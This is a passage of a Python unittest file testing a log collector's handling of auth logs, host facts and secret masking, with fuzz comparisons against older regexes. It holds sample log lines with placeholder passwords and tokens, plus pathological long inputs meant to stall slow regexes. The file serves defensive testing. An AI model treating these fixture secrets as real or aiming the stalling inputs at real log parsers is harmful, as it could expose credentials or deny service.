"""Collector module, masking and limit tests against fixture directories.

Standard library `unittest` only, Python 3.9 compatible, like
test_collector.py. The collector is loaded from its file and pointed at a
temporary directory laid out like a server (its ROOT), which only tests can do.
"""

import base64
import collections
import contextlib
import datetime
import errno
import gzip
import hashlib
import importlib.util
import io
import json
import os
import random
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time
import types
import unittest
import unittest.mock
from pathlib import Path

from checker.record_shapes import misshapen, misshapen_meta

COLLECTOR = Path(__file__).resolve().parents[2] / "checker" / "collector" / "collector.py"
NOW = time.time()
DAY = 86400


def load_collector(root):
    spec = importlib.util.spec_from_file_location("collector_under_test", COLLECTOR)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    module.ROOT = root
    # Don't renice the test runner itself; priority has its own test.
    module.lower_priority = lambda: {"nice": None, "io": "unchanged"}
    return module


# The collector reads its table of mounts by its own PID, which here is the test's.
OWN_MOUNTS = f"proc/{os.getpid()}/mountinfo"


def settings(
    modules, days=30, source_bytes=1 << 20, module_seconds=60, home_text=None, mail_key=None
):
    since = datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(days=days)
    value = {
        "protocol": 1,
        "run_id": "t",
        "since": since.isoformat(),
        "modules": modules,
        "limits": {
            "overall_seconds": 120,
            "module_seconds": module_seconds,
            "source_bytes": source_bytes,
        },
    }
    if home_text is not None:
        value["home_text"] = home_text
    if mail_key is not None:
        value["mail_key"] = mail_key
    return json.dumps(value)


def shaped(records):
    """Every record as the analysis expects the collector to send it: a
    field of another type would be set aside as a gap (record_shapes)."""
    for record in records:
        if record.get("type") == "record":
            field = misshapen(record["module"], record["name"], record["data"])
            assert field is None, (record["module"], record["name"], field, record["data"])
        elif record.get("type") == "source_start":
            field = misshapen_meta(record.get("meta") or {})
            assert field is None, (record["name"], field, record["meta"])
    return records


def collect(root, modules, collector=None, **kwargs):
    collector = collector or load_collector(root)
    out = io.BytesIO()
    collector.main(settings(modules, **kwargs), out=out)
    return shaped([json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()])


def collect_with(root, modules, **extra):
    """collect, with settings the helper doesn't name."""
    collector = load_collector(root)
    value = json.loads(settings(modules))
    value.update(extra)
    out = io.BytesIO()
    collector.main(json.dumps(value), out=out)
    return shaped([json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()])


def sources(records):
    """Reassemble every source: {name: (start, content bytes, end)}."""
    starts, data, result = {}, {}, {}
    for record in records:
        if record["type"] == "source_start":
            starts[record["source_id"]] = record
            data[record["source_id"]] = b""
        elif record["type"] == "chunk":
            if record["encoding"] == "base64":
                piece = base64.b64decode(record["data"])
            else:
                piece = record["data"].encode("utf-8")
            data[record["source_id"]] += piece
        elif record["type"] == "source_end":
            start = starts[record["source_id"]]
            result[start["name"]] = (start, data[record["source_id"]], record)
    return result


def named(records, name):
    return [r for r in records if r["type"] == "record" and r["name"] == name]


class FixtureRoot(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.root)

    def write(self, relative, data, age_days=0.0):
        target = Path(self.root, relative)
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
        when = NOW - age_days * DAY
        os.utime(target, (when, when))
        return target


RHEL_SECURE = (
    b"Oct 25 09:01:02 web01 sshd[812]: Accepted publickey for jch from 203.0.113.5 port 52114"
    b" ssh2: ED25519 SHA256:abc\n"
    b"Oct 25 09:02:10 web01 sudo[901]: jch : TTY=pts/0 ; PWD=/home/jch ; USER=root ;"
    b" COMMAND=/usr/bin/mysql -u root -pS3cretPw\n"
)
UBUNTU_AUTH = (
    b"2026-10-25T09:01:02.123456+00:00 web02 sshd[812]: Failed password for root from"
    b" 198.51.100.7 port 4711 ssh2\n"
    b"2026-10-25T09:03:00.000000+00:00 web02 sudo[903]: jch : COMMAND=/usr/bin/curl"
    b" https://deploy:hunter2@example.com/hook\n"
)


class AuthLogTests(FixtureRoot):
    def test_rhel_layout_respects_the_window(self):
        self.write("var/log/secure", RHEL_SECURE)
        self.write("var/log/secure-20261018", b"older but in window\n", age_days=7)
        self.write("var/log/secure-20260801", b"before the window\n", age_days=85)
        records = collect(self.root, ["auth_log"])
        sent = sources(records)
        self.assertEqual(sorted(sent), ["/var/log/secure", "/var/log/secure-20261018"])
        summary = named(records, "summary")[0]["data"]
        self.assertEqual(summary, {"files_found": 3, "files_sent": 2, "files_before_window": 1})
        self.assertEqual(records[-1]["status"], "complete")

    def test_sources_are_sent_oldest_first(self):
        self.write("var/log/secure", RHEL_SECURE)
        self.write("var/log/secure-20261018", b"older\n", age_days=7)
        names = [r["name"] for r in collect(self.root, ["auth_log"]) if r["type"] == "source_start"]
        self.assertEqual(names, ["/var/log/secure-20261018", "/var/log/secure"])

    def test_ubuntu_layout_decompresses_rotations(self):
        self.write("var/log/auth.log", UBUNTU_AUTH)
        self.write("var/log/auth.log.1", b"yesterday\n", age_days=1)
        self.write("var/log/auth.log.2.gz", gzip.compress(b"two days ago\n"), age_days=2)
        sent = sources(collect(self.root, ["auth_log"]))
        start, content, end = sent["/var/log/auth.log.2.gz"]
        self.assertEqual(start["meta"]["compressed"], "gzip")
        self.assertEqual(content, b"two days ago\n")
        self.assertEqual(end["bytes"], len(b"two days ago\n"))

    def test_secrets_are_masked_and_counted(self):
        self.write("var/log/secure", RHEL_SECURE)
        self.write("var/log/auth.log", UBUNTU_AUTH)
        sent = sources(collect(self.root, ["auth_log"]))
        _, content, end = sent["/var/log/secure"]
        self.assertNotIn(b"S3cretPw", content)
        self.assertIn(b"-p[MASKED:mysql_password]", content)
        self.assertIn(b"PWD=/home/jch", content)  # sudo's working directory is kept
        self.assertEqual(end["masked"], {"mysql_password": 1})
        _, content, end = sent["/var/log/auth.log"]
        self.assertNotIn(b"hunter2", content)
        self.assertIn(b"Failed password for root", content)
        self.assertEqual(end["masked"], {"url_password": 1})

    def test_file_metadata(self):
        target = self.write("var/log/secure", RHEL_SECURE)
        os.chmod(target, 0o600)
        start, _, _ = sources(collect(self.root, ["auth_log"]))["/var/log/secure"]
        meta = start["meta"]
        self.assertEqual(meta["size"], len(RHEL_SECURE))
        self.assertEqual(meta["mode"], "0600")
        self.assertIsNone(meta["compressed"])
        self.assertEqual(meta["inode"], os.stat(target).st_ino)

    def test_size_cap_truncates(self):
        self.write("var/log/secure", b"x" * 99 + b"\n" + b"y" * 900 + b"\n")
        _, content, end = sources(collect(self.root, ["auth_log"], source_bytes=100))[
            "/var/log/secure"
        ]
        self.assertEqual(end["bytes"], 100)
        self.assertTrue(end["truncated"])
        self.assertEqual(end["truncated_reason"], "size")
        self.assertEqual(len(content), 100)

    def test_exactly_at_cap_is_not_truncated(self):
        self.write("var/log/secure", b"z" * 99 + b"\n")
        _, _, end = sources(collect(self.root, ["auth_log"], source_bytes=100))["/var/log/secure"]
        self.assertFalse(end["truncated"])

    def test_large_file_is_chunked_in_order(self):
        line = b"Oct 25 09:00:00 web01 sshd[1]: Connection closed by 192.0.2.1 port 22\n"
        data = line * 4000  # about 280 KiB
        self.write("var/log/secure", data)
        records = collect(self.root, ["auth_log"])
        chunks = [r for r in records if r["type"] == "chunk"]
        self.assertGreaterEqual(len(chunks), 4)
        self.assertEqual([c["seq"] for c in chunks], list(range(len(chunks))))
        self.assertEqual(sources(records)["/var/log/secure"][1], data)

    def test_non_utf8_content_travels_as_base64(self):
        self.write("var/log/secure", b"latin-1 \xe9t\xe9\n")
        records = collect(self.root, ["auth_log"])
        chunk = [r for r in records if r["type"] == "chunk"][0]
        self.assertEqual(chunk["encoding"], "base64")
        self.assertEqual(sources(records)["/var/log/secure"][1], b"latin-1 \xe9t\xe9\n")

    def test_log_linked_to_dev_null_is_reported_not_read(self):
        Path(self.root, "var/log").mkdir(parents=True)
        os.symlink("/dev/null", Path(self.root, "var/log/auth.log"))
        records = collect(self.root, ["auth_log"])
        unreadable = named(records, "unreadable_file")[0]["data"]
        self.assertEqual(unreadable["path"], "/var/log/auth.log")
        self.assertEqual(unreadable["file_type"], "l")
        self.assertEqual(unreadable["link_target"], "/dev/null")
        self.assertEqual(sources(records), {})

    def test_fifo_does_not_hang_the_collector(self):
        Path(self.root, "var/log").mkdir(parents=True)
        os.mkfifo(Path(self.root, "var/log/secure"))
        started = time.monotonic()
        records = collect(self.root, ["auth_log"])
        self.assertLess(time.monotonic() - started, 10)
        self.assertEqual(named(records, "unreadable_file")[0]["data"]["file_type"], "p")

    def test_time_limit_stops_the_module(self):
        self.write("var/log/secure", RHEL_SECURE)
        records = collect(self.root, ["auth_log"], module_seconds=1e-9)
        trailer = records[-1]
        self.assertEqual(trailer["modules"]["auth_log"]["status"], "timeout")
        self.assertEqual(trailer["status"], "partial")

    def test_no_auth_logs_at_all(self):
        Path(self.root, "var/log").mkdir(parents=True)
        records = collect(self.root, ["auth_log"])
        self.assertEqual(named(records, "summary")[0]["data"]["files_found"], 0)
        self.assertEqual(records[-1]["status"], "complete")

    def test_reading_leaves_files_untouched(self):
        target = self.write("var/log/secure", RHEL_SECURE)
        old_atime = NOW - 3 * DAY  # older than mtime: relatime would update it
        os.utime(target, (old_atime, NOW))
        before = os.stat(target)
        collect(self.root, ["auth_log"])
        after = os.stat(target)
        self.assertEqual(
            (before.st_mtime, before.st_ctime, before.st_size, before.st_atime),
            (after.st_mtime, after.st_ctime, after.st_size, after.st_atime),
        )


class AuthLogReviewTests(FixtureRoot):
    """Cases from the Copilot review of PR #5."""

    def test_secret_in_a_line_longer_than_a_chunk_is_masked(self):
        self.write("var/log/secure", b" " * 65532 + b"password=hunter2\n")
        _, content, end = sources(collect(self.root, ["auth_log"]))["/var/log/secure"]
        self.assertNotIn(b"hunter2", content)
        self.assertEqual(end["masked"], {"password": 1})

    def test_oversized_lines_are_withheld_not_sent_unmasked(self):
        collector = load_collector(self.root)
        collector.MAX_LINE = 50
        self.write("var/log/secure", b"short\n" + b"x" * 120 + b" password=hunter2\nnext\n")
        out = io.BytesIO()
        collector.main(settings(["auth_log"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        _, content, end = sources(records)["/var/log/secure"]
        self.assertEqual(content, b"short\n[MASKED:oversized_line 138 bytes]\nnext\n")
        self.assertEqual(end["bytes"], 6 + 138 + 5)
        self.assertEqual(end["masked"], {"oversized_line": 1})

    def test_compressed_logs_that_cannot_be_opened_are_not_sent_raw(self):
        collector = load_collector(self.root)
        collector._OPENERS.pop(".xz", None)  # as on a Python built without lzma
        self.write("var/log/auth.log.2.xz", b"\xfd7zXZ\x00 compressed bytes")
        self.write("var/log/auth.log.3.zst", b"\x28\xb5\x2f\xfd compressed bytes")
        out = io.BytesIO()
        collector.main(settings(["auth_log"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        self.assertEqual(sources(records), {})
        unreadable = {r["data"]["path"]: r["data"] for r in named(records, "unreadable_file")}
        self.assertIn("bypass secret masking", unreadable["/var/log/auth.log.2.xz"]["reason"])
        self.assertIn("zstd", unreadable["/var/log/auth.log.3.zst"]["reason"])

    def test_old_symlink_replacing_the_log_is_still_reported(self):
        Path(self.root, "var/log").mkdir(parents=True)
        link = Path(self.root, "var/log/auth.log")
        os.symlink("/dev/null", link)
        old = NOW - 90 * DAY
        os.utime(link, (old, old), follow_symlinks=False)
        records = collect(self.root, ["auth_log"])
        self.assertEqual(named(records, "unreadable_file")[0]["data"]["link_target"], "/dev/null")

    def test_unlistable_log_directory_is_an_error_not_ok(self):
        records = collect(self.root, ["auth_log"])  # no var/log at all
        self.assertEqual(records[-1]["modules"]["auth_log"]["status"], "error")
        self.assertEqual(records[-1]["status"], "partial")


class HostFactsTests(FixtureRoot):
    def test_records_from_fixture_files(self):
        self.write(
            "etc/os-release",
            b'NAME="Rocky Linux"\nID="rocky"\nVERSION_ID="9.6"\nID_LIKE="rhel centos fedora"\n',
        )
        self.write("etc/machine-id", b"0123456789abcdef0123456789abcdef\n")
        self.write("proc/uptime", b"86400.50 170000.00\n")
        self.write("proc/stat", b"cpu  1 2 3\nbtime 1792900000\n")
        self.write("proc/sys/kernel/tainted", b"4096\n")
        self.write("proc/meminfo", b"MemTotal:        4015636 kB\nMemFree: 1 kB\n")
        self.write("sys/fs/selinux/enforce", b"1")
        records = collect(self.root, ["host_facts"])
        facts = {r["name"]: r["data"] for r in records if r["type"] == "record"}
        self.assertEqual(facts["os_release"]["ID"], "rocky")
        self.assertEqual(facts["os_release"]["ID_LIKE"], "rhel centos fedora")
        self.assertEqual(facts["machine_id"]["machine_id"], "0123456789abcdef0123456789abcdef")
        self.assertEqual(facts["uptime"]["seconds"], 86400.5)
        self.assertTrue(facts["uptime"]["boot_time"].startswith("2026-10-25"))
        self.assertEqual(facts["kernel_taint"]["value"], 4096)
        self.assertEqual(facts["hardware"]["memory_kb"], 4015636)
        self.assertEqual(facts["mandatory_access_control"]["selinux"], "enforcing")
        self.assertIsNone(facts["mandatory_access_control"]["apparmor_enabled"])
        self.assertEqual(records[0]["host"]["os_id"], "rocky")

    def test_time_limit_stops_the_module(self):
        records = collect(self.root, ["host_facts"], module_seconds=1e-9)
        self.assertEqual(records[-1]["modules"]["host_facts"]["status"], "timeout")

    def test_missing_files_give_nulls_not_failures(self):
        records = collect(self.root, ["host_facts"])
        facts = {r["name"]: r["data"] for r in records if r["type"] == "record"}
        self.assertEqual(facts["os_release"], {})
        self.assertIsNone(facts["machine_id"]["machine_id"])
        self.assertIsNone(facts["kernel_taint"]["value"])
        self.assertEqual(records[-1]["status"], "complete")


# Seconds a hostile line may take: a quadratic rule takes minutes to hours on one, and a
# busy CI runner can take several seconds on a linear one.
SLOW = 30


class MaskingTests(unittest.TestCase):
    def setUp(self):
        self.collector = load_collector("/")
        # The local accounts the unknown_user rule keeps (not this machine's).
        self.collector._LOCAL_ACCOUNT_NAMES = frozenset({b"root", b"jch"})

    def mask(self, text):
        return self.collector.mask_text(text)

    def test_ordinary_log_lines_are_untouched(self):
        for line in (
            b"sshd[1]: Failed password for invalid user jch from 192.0.2.9 port 22 ssh2\n",
            b"sudo: pam_unix(sudo:auth): auth could not identify password for [jch]\n",
            b"sudo: jch : TTY=pts/0 ; PWD=/srv/app ; USER=root ; COMMAND=/usr/bin/systemctl\n",
            b"sshd[2]: Accepted publickey for jch from 192.0.2.9 port 5 ssh2: ED25519 SHA256:x\n",
            b"passwd[3]: pam_unix(passwd:chauthtok): password changed for jch\n",
            b"sshd[4]: pam_unix(sshd:auth): authentication failure; logname= uid=0 rhost=x\n",
            b"sshd[5]: Postponed keyboard-interactive/pam for jch from 192.0.2.9 port 5\n",
        ):
            self.assertEqual(self.mask(line), (line, {}), line)

    def test_failed_login_names_are_kept_only_for_local_accounts(self):
        cases = {
            b"sshd[1]: Invalid user Summer2026! from 192.0.2.9 port 22\n": (
                b"sshd[1]: Invalid user [MASKED:unknown_user] from 192.0.2.9 port 22\n"
            ),
            b"sshd[1]: Failed password for invalid user two words from 192.0.2.9 port 22 ssh2\n": (
                b"sshd[1]: Failed password for invalid user [MASKED:unknown_user] from"
                b" 192.0.2.9 port 22 ssh2\n"
            ),
            b"sshd[1]: Connection closed by invalid user hunter2 192.0.2.9 port 22 [preauth]\n": (
                b"sshd[1]: Connection closed by invalid user [MASKED:unknown_user] 192.0.2.9"
                b" port 22 [preauth]\n"
            ),
            b"sshd[1]: Invalid user root from 192.0.2.9 port 22\n": (
                b"sshd[1]: Invalid user root from 192.0.2.9 port 22\n"
            ),
            b"login[2]: FAILED LOGIN 1 FROM tty1 FOR 'Pa ss', User not known to the module\n": (
                b"login[2]: FAILED LOGIN 1 FROM tty1 FOR [MASKED:unknown_user], User not known"
                b" to the module\n"
            ),
            b"login[2]: FAILED LOGIN 1 FROM tty1 FOR 'jch', Authentication failure\n": (
                b"login[2]: FAILED LOGIN 1 FROM tty1 FOR 'jch', Authentication failure\n"
            ),
            b"su[3]: user Secret99 does not exist\n": (
                b"su[3]: user [MASKED:unknown_user] does not exist\n"
            ),
            b"sshd[4]: pam_sss(sshd:auth): received for user Xyz123: 10 (User not known)\n": (
                b"sshd[4]: pam_sss(sshd:auth): received for user [MASKED:unknown_user]: 10"
                b" (User not known)\n"
            ),
        }
        for line, expected in cases.items():
            self.assertEqual(self.mask(line)[0], expected, line)

    def test_nsswitch_lines_are_kept_only_in_nsswitch_conf(self):
        # Anywhere else, "passwd: db" may be a password: masked as before.
        self.assertEqual(self.mask(b"passwd: files\n")[0], b"passwd: [MASKED:password]\n")
        line = self.collector.nsswitch_line
        masker = self.collector.Masker()
        # In nsswitch.conf, a database line's sources show, whatever they're called.
        for kept in (
            b"passwd:     files sss systemd\n",
            b"passwd: evil files sss\n",
            b"passwd:evil files\n",
            b"passwd: files cache_oslogin oslogin\r\n",
            b"group:      files sss [SUCCESS=merge] systemd\n",
            b"hosts: files [!UNAVAIL=return][NOTFOUND=return] dns\n",
            b"passwd:\n",
        ):
            self.assertEqual(line(kept, masker), kept)
        # A comment after it, and any line that isn't one, are masked as usual.
        self.assertEqual(
            line(b"passwd: files # password=hunter2\n", masker),
            b"passwd: files # password=[MASKED:password]\n",
        )
        for masked in (b"passwd: $6$salt$hash\n", b"passwd: files\rpassword=x\n"):
            self.assertIn(b"[MASKED:password]", line(masked, masker))

    def test_an_nsswitch_line_cannot_make_masking_slow(self):
        line, masker = self.collector.nsswitch_line, self.collector.Masker()
        for hostile in (
            b"passwd: " + b"[SUCCESS=return] " * 40000 + b"!",
            b"passwd:" + b" " * 500000 + b"$",
            b"passwd: a" + b" " * 500000 + b"$",
        ):
            started = time.monotonic()
            line(hostile, masker)
            self.assertLess(time.monotonic() - started, SLOW)

    # The pattern sudo_rule_end replaces (quadratic on a word and a long run of blanks).
    OLD_SUDO_RULE = re.compile(
        rb"^\s*!?[%+]?(?:#[0-9]+|:?[\w.@$\\-]+)(?:\s*,\s*!?[%+]?(?:#[0-9]+|:?[\w.@$\\-]+))*"
        rb"\s+[\w.@!*,/\s-]+?="
    )

    def test_sudo_rule_end_agrees_with_the_pattern_it_replaces(self):
        end = self.collector.sudo_rule_end
        lines = [
            b"root ALL=(ALL:ALL) ALL\n",
            b"%wheel  ALL=(ALL)  NOPASSWD: ALL\n",
            b"alice, bob ,%admin host1,host2 = (root) /bin/ls\n",
            b"#1000 ALL=ALL\n",
            b"!%#12 ALL=ALL\n",
            b"a ,b=x\n",
            b"Defaults env_reset\n",
            b"password = hunter2\n",
            b"key=value\n",
            b"   \n",
            b"=\n",
        ]
        rng = random.Random(250)  # noqa: S311 - a repeatable test, not a secret
        alphabet = b"ab1_.@$\\-!%+#:, \t=*/()x"
        for _ in range(30000):
            lines.append(bytes(rng.choice(alphabet) for _ in range(rng.randint(0, 14))))
        for line in lines:
            old = self.OLD_SUDO_RULE.match(line)
            self.assertEqual(end(line), old.end() if old else None, line)

    def test_sudo_lines_cannot_make_masking_slow(self):
        for hostile in (
            b"passwd" + b" " * 500000 + b"!\n",
            b"a ," * 200000 + b"$=\n",
            b"root ALL=" + b"NOPASSWD:" * 100000 + b"\n",
        ):
            started = time.monotonic()
            self.mask(hostile)
            self.assertLess(time.monotonic() - started, SLOW)

    def test_text_like_a_held_tag_is_left_alone(self):
        # A huge number in it once raised (and ended the module); "01" isn't tag 1.
        for line in (
            b"root ALL=x \x00sudo-tag-" + b"9" * 4301 + b"\x00\n",
            b"root ALL=\x00sudo-tag-00\x00, NOPASSWD: y\n",
        ):
            self.assertEqual(self.mask(line)[0], line)

    def test_many_sudo_tags_are_all_put_back(self):
        line = b"root ALL=" + b"NOPASSWD: /bin/a, PASSWD: /bin/b, " * 50 + b"/bin/c\n"
        self.assertEqual(self.mask(line)[0], line)

    # The patterns of the rules now matched in one pass or rewritten, as they were: each new
    # one must find exactly their spans (they were quadratic on some long lines).
    QUOTED = rb'"(?:[^"\\\n]|\\.)*"|\'(?:[^\'\\\n]|\\.)*\''
    OLD_RULES = {
        "auth_header": re.compile(
            rb"(?i)authorization:\s*(?:bearer|basic|token)?\s*(?!\[MASKED:)([^\s\"']+)"
        ),
        "mysql_password": re.compile(
            rb"\b(?:mysql|mariadb|mysqldump|mysqladmin)\b[^\n]*?\s-p(?!\[MASKED:)("
            + QUOTED
            + rb"|\S+)"
        ),
        "jwt": re.compile(
            rb"\b(?!\[MASKED:)(eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,})"
        ),
        "tool_login": re.compile(
            rb"\b(?:docker|podman|buildah|skopeo|helm|nerdctl)\b[^\n]{0,256}?\blogin\b"
            rb"[^\n]{0,256}?\s-p\s*(?!\[MASKED:)(" + QUOTED + rb"|\S+)"
        ),
        "htpasswd": re.compile(
            rb"\bhtpasswd\s+(?:-[A-Za-z]+\s+){0,8}?(?:-[A-Za-z]*b[A-Za-z]*\s+)"
            rb"(?:-[A-Za-z]+\s+){0,8}\S+\s+\S+\s+(?!\[MASKED:)(" + QUOTED + rb"|\S+)"
        ),
    }
    OLD_SUDO_SPEC = re.compile(rb"\s*(?:\([^)\n]*\)\s*)?((?:[A-Z_]+:\s*)+)")

    def new_rule(self, name):
        """The rule now standing for OLD_RULES[name] (or the generic password rule)."""
        for kind, pattern in self.collector.MASKING_RULES:
            source = getattr(pattern, "pattern", b"")
            if (
                (name == kind and name in ("auth_header", "mysql_password", "jwt"))
                or (name == "tool_login" and type(pattern).__name__ == "_ToolLogin")
                or (name == "htpasswd" and b"htpasswd" in source)
                or (name == "password" and b"apikey" in source)
            ):
                return pattern
        raise AssertionError(name)

    @staticmethod
    def spans(pattern, data):
        return [(m.start(1), m.end(1)) for m in pattern.finditer(data)]

    def fuzz(self, pieces, count=4000, longest=12, seed=0):
        rng = random.Random(seed)  # noqa: S311 - a repeatable test, not a secret
        for _ in range(count):
            yield b"".join(rng.choice(pieces) for _ in range(rng.randint(0, longest)))

    def test_rewritten_rules_find_exactly_what_their_patterns_found(self):
        common = [b" ", b"  ", b"\t", b"\n", b"x", b"ab", b"=", b":", b'"', b"'", b"[MASKED:"]
        cases = {
            "auth_header": [b"Authorization:", b"authorization:", b"bearer", b"Basic", b"token"],
            "mysql_password": [b"mysql", b"mariadb", b"mysqldump", b"mysqladmin", b"-p", b" -p",
                               b"-pS3", b'"q w"'],
            "jwt": [b"eyJ", b"eyJabcdefgh", b".eyJabcdefgh", b".abcdefgh", b"abcdefgh",
                    b"eyJabcdefgh.eyJabcdefgh.", b".", b"-", b"_", b"eyJ-", b"1234"],
            "tool_login": [b"docker", b"podman", b"helm", b"login", b" login ", b"-p", b" -p",
                           b"x" * 100, b"-pS3"],
            "htpasswd": [b"htpasswd", b" -b", b" -cb", b" -B", b" -x", b"-", b"b", b"file",
                         b"user", b"pw", b"htpasswd -b f u ", b"htpasswd -c -bB ", b" f u p"],
        }  # fmt: skip
        for name, pieces in cases.items():
            old, new = self.OLD_RULES[name], self.new_rule(name)
            for seed, longest in ((1, 8), (2, 16), (3, 40)):
                for data in self.fuzz(pieces + common, longest=longest, seed=seed):
                    self.assertEqual(self.spans(new, data), self.spans(old, data), (name, data))

    def test_the_generic_password_rule_finds_exactly_what_its_pattern_found(self):
        # Built from the rule's own pieces, with the key part as it was.
        source = self.new_rule("password").pattern
        head, rest = source.split(b"(?=[A-Za-z0-9_.-]*?(?:", 1)
        words, tail = rest.split(b"))[A-Za-z0-9_.-]*", 1)
        old = re.compile(head + b"[A-Za-z0-9_.-]*(?:" + words + b")[A-Za-z0-9_.-]*" + tail)
        pieces = [b"password", b"PASSWD", b"pwd", b"PWD", b"secret", b"token", b"api_key",
                  b"apikey", b"auth", b"authorization", b"access-key", b"db_", b".", b"-", b"(",
                  b"success=die", b"x", b" ", b"=", b":", b'"', b"'", b"s3", b"&",
                  b"\t"]  # fmt: skip
        new = self.new_rule("password")
        for seed, longest in ((4, 8), (5, 16), (6, 30)):
            for data in self.fuzz(pieces, count=6000, longest=longest, seed=seed):
                self.assertEqual(self.spans(new, data), self.spans(old, data), data)

    def test_sudo_specs_find_exactly_what_their_pattern_found(self):
        rng = random.Random(7)  # noqa: S311 - a repeatable test, not a secret
        pieces = [b"(", b")", b",", b" ", b"\n", b"NOPASSWD:", b"SETENV:", b"A_:", b"root",
                  b"(root)", b"/bin/x", b"\t", b":"]  # fmt: skip
        for data in self.fuzz(pieces, count=8000, longest=20, seed=8):
            starts = sorted(rng.sample(range(len(data) + 1), min(len(data) + 1, 4)))
            specs = self.collector._SudoSpecs(data)
            for start in starts:
                old = self.OLD_SUDO_SPEC.match(data, start)
                self.assertEqual(specs.tags(start), old.span(1) if old else None, (data, start))

    def test_a_runas_list_with_a_group_keeps_its_rule_whole(self):
        # "ALL:ALL" after a comma read as a tag: the rule's text was copied and its command
        # masked as a password.
        line = b"deploy ALL=(www-data,ALL:ALL) NOPASSWD: /usr/bin/systemctl\n"
        self.assertEqual(self.mask(line)[0], line)

    def test_overlapping_sudo_specs_are_not_copied_again(self):
        # A "(" after a comma inside "(...)" used to copy text once per comma.
        line = b"a b=" + b",(" * 2000 + b") NOPASSWD: x\n"
        self.assertLess(len(self.mask(line)[0]), 2 * len(line))

    def test_long_lines_cannot_make_any_rule_slow(self):
        for hostile in (
            b"authorization:" + b" " * 300000,
            b"pwd" * 100000,
            b"htpasswd -" + b"b" * 300000 + b"0",
            b"a b=" + b",(" * 150000,
            b"a b =" + b"(," * 75000 + b")" + b" " * 150000 + b"X",
            b"mysql -px " * 30000,
            b"mysql " * 50000,
            b"eyJ-" * 75000,
            b"docker login " * 25000,
        ):
            started = time.monotonic()
            self.mask(hostile + b"\n")
            self.assertLess(time.monotonic() - started, SLOW, hostile[:20])

    def test_a_commented_nsswitch_line_is_kept_only_with_known_sources(self):
        line, masker = self.collector.nsswitch_line, self.collector.Masker()
        for kept in (b"# passwd:    db files\n", b"#hosts: files mdns4_minimal [NOTFOUND=return]\n",
                     b"# passwd: files cache_oslogin oslogin\n"):  # fmt: skip
            self.assertEqual(line(kept, masker), kept)
        # A comment is free text: anything else on it is masked as usual.
        for masked in (b"# passwd: Winter2026 temp root password\n",
                       b"# passwd: files AKIAIOSFODNN7EXAMPLE\n"):  # fmt: skip
            self.assertNotEqual(line(masked, masker), masked)

    def test_failed_login_names_are_masked_whole(self):
        # A typed password can hold spaces, colons and quotes: the whole name
        # up to its message's boundary is masked, never just a first word.
        cases = {
            b"sshd[1]: Connection closed by invalid user two words 192.0.2.9 port 22 [preauth]\n": (
                b"sshd[1]: Connection closed by invalid user [MASKED:unknown_user] 192.0.2.9"
                b" port 22 [preauth]\n"
            ),
            b"sshd[1]: Disconnected from invalid user pass word [preauth]\n": (
                b"sshd[1]: Disconnected from invalid user [MASKED:unknown_user] [preauth]\n"
            ),
            b"login[2]: FAILED LOGIN 1 FROM tty1 FOR 'root'hunter2', User not known\n": (
                b"login[2]: FAILED LOGIN 1 FROM tty1 FOR [MASKED:unknown_user], User not known\n"
            ),
            b"su[3]: user two words does not exist or the user entry is bad\n": (
                b"su[3]: user [MASKED:unknown_user] does not exist or the user entry is bad\n"
            ),
            b"sshd[4]: pam_sss(sshd:auth): received for user a b:c: 10 (User not known)\n": (
                b"sshd[4]: pam_sss(sshd:auth): received for user [MASKED:unknown_user]: 10"
                b" (User not known)\n"
            ),
        }
        for line, expected in cases.items():
            self.assertEqual(self.mask(line)[0], expected, line)

    def test_quotes_never_turn_a_typed_name_into_an_account(self):
        cases = {
            b"login[2]: FAILED LOGIN 1 FROM tty1 FOR 'Alpha17', Omega42', User not known\n": (
                b"login[2]: FAILED LOGIN 1 FROM tty1 FOR [MASKED:unknown_user], User not known\n"
            ),
            b"login[2]: FAILED LOGIN 1 FROM tty1 FOR ''root'', User not known\n": (
                b"login[2]: FAILED LOGIN 1 FROM tty1 FOR [MASKED:unknown_user], User not known\n"
            ),
            b"login[2]: FAILED LOGIN 1 FROM tty1 FOR 'root', Authentication failure\n": (
                b"login[2]: FAILED LOGIN 1 FROM tty1 FOR 'root', Authentication failure\n"
            ),
            b"sshd[1]: Invalid user root' from 192.0.2.9 port 22\n": (
                b"sshd[1]: Invalid user [MASKED:unknown_user] from 192.0.2.9 port 22\n"
            ),
            b"sshd[1]: Invalid user 'root' from 192.0.2.9 port 22\n": (
                b"sshd[1]: Invalid user [MASKED:unknown_user] from 192.0.2.9 port 22\n"
            ),
        }
        for line, expected in cases.items():
            self.assertEqual(self.mask(line)[0], expected, line)

    def test_more_failed_login_formats(self):
        cases = {
            b"login[2]: FAILED LOGIN (1) on '/dev/tty1' FOR 'Summer2026!', Auth failure\n": (
                b"login[2]: FAILED LOGIN (1) on '/dev/tty1' FOR [MASKED:unknown_user],"
                b" Auth failure\n"
            ),
            b"login[2]: FAILED LOGIN (1) on '/dev/pts/0' from 'h' FOR 'x y', User not known\n": (
                b"login[2]: FAILED LOGIN (1) on '/dev/pts/0' from 'h' FOR [MASKED:unknown_user],"
                b" User not known\n"
            ),
            b"sshd[4]: pam_sss(sshd:auth): authentication failure; logname= uid=0 euid=0"
            b" tty=ssh ruser= rhost=192.0.2.9 user=Summer2026!\n": (
                b"sshd[4]: pam_sss(sshd:auth): authentication failure; logname= uid=0 euid=0"
                b" tty=ssh ruser= rhost=192.0.2.9 user=[MASKED:unknown_user]\n"
            ),
            b"sshd[4]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0"
            b" tty=ssh ruser= rhost=192.0.2.9  user=jch\n": (
                b"sshd[4]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0"
                b" tty=ssh ruser= rhost=192.0.2.9  user=jch\n"
            ),
        }
        for line, expected in cases.items():
            self.assertEqual(self.mask(line)[0], expected, line)

    def test_command_line_passwords(self):
        cases = {
